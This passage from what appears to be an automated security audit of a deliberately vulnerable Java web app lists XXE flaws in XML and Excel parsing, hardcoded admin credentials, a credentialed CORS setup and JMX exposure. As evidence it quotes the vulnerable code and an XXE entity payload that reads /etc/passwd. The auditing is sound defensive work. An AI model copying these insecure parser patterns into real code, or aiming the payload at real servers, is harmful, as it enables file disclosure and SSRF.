SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `SAXParserFactory` is not configured to disable external entities. The resulting `XMLReader` is vulnerable to XXE attacks, allowing an attacker to read local files or perform SSRF.

### [CRITICAL] XML External Entity (XXE) Injection in DocumentHelper
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` uses a default configuration that does not disable external entities. This allows an attacker to exploit XXE vulnerabilities to read local files or access internal resources.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [CRITICAL] XML External Entity (XXE) Injection via Apache POI
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The application uses Apache POI to parse an uploaded Excel file (`.xlsx`) without disabling external entity resolution. In versions of `poi-ooxml` prior to 3.15, the underlying XML parser is vulnerable to XXE. An attacker can craft a malicious `.xlsx` file containing an XML declaration that references an external entity (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`). When the server processes the file, it will read the local file and include its contents in the response or allow for Server-Side Request Forgery (SSRF) and Denial of Service (DoS). The code comments explicitly acknowledge this vulnerability and the fix (updating to 3.15+), but the code itself does not implement any mitigation (such as using a secure `XMLInputFactory` or ensuring the dependency is updated).

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) Injection via xlsx-streamer
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: The application uses the `xlsx-streamer` library to parse an uploaded Excel file. Versions of `xlsx-streamer` prior to 2.1.0 are vulnerable to XML External Entity (XXE) injection because they do not disable external entity resolution by default. An attacker can craft a malicious `.xlsx` file containing a crafted `xl/workbook.xml` (or related XML parts) that references external entities. When the server parses this file, it may disclose sensitive files from the server's filesystem (e.g., `/etc/passwd`), perform Server-Side Request Forgery (SSRF) to internal services, or cause Denial of Service. The comment in the code explicitly acknowledges this vulnerability and suggests updating the library, confirming the presence of the vulnerable dependency usage.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [CRITICAL] Hardcoded Credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```java
auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The application uses in-memory authentication with hardcoded usernames and passwords (`joychou`/`joychou123` and `admin`/`admin123`). Since these credentials are stored in the source code, anyone with access to the codebase or the compiled artifact can easily extract them. An attacker can use these credentials to log in as an administrator, leading to complete compromise of the application and potential data breach or system takeover.

### [MEDIUM] Insecure CORS Configuration
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:101`
- **CWE**: CWE-942
- **Evidence**:
```java
configuration.setAllowedOrigins(allowOrigins);
configuration.setAllowCredentials(true);
```
- **Explanation**: The CORS configuration allows specific origins (`joychou.org`, `https://test.joychou.me`) to make credentialed requests (`setAllowCredentials(true)`). If any of these domains are compromised, or if an attacker can register a subdomain (if wildcard matching were used, though not here, it's a risk pattern), or if the `joychou.org` domain is misconfigured to allow subdomain takeover, an attacker could make cross-origin requests with the victim's cookies. More critically, `joychou.org` is listed without a scheme (http/https), which might be interpreted strictly or loosely depending on the Spring version, but generally, allowing credentials from a broad domain like `joychou.org` increases the attack surface. If an attacker can control a subdomain of `joychou.org` (e.g., via a forgotten subdomain or DNS misconfiguration), they could potentially exploit this to read sensitive data from the API if the API is accessible from that origin.

## src/main/resources/logback-online.xml

### [MEDIUM] JMX Configuration Exposure
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-284
- **Evidence**:
```xml
<jmxConfigurator/>
```
- **Explanation**: The `<jmxConfigurator/>` element enables the Logback JMX (Java Management Extensions) interface. This allows remote or local users with access to the JMX port to dynamically reconfigure the logging system at runtime. An attacker could exploit this to disable logging (to hide their tracks), change log levels to verbose (to cause denial of service via disk exhaustion or performance degradation), or redirect log output to external endpoints. If the JMX port is exposed to the network or accessible by other processes on the host, this constitutes a significant security risk.
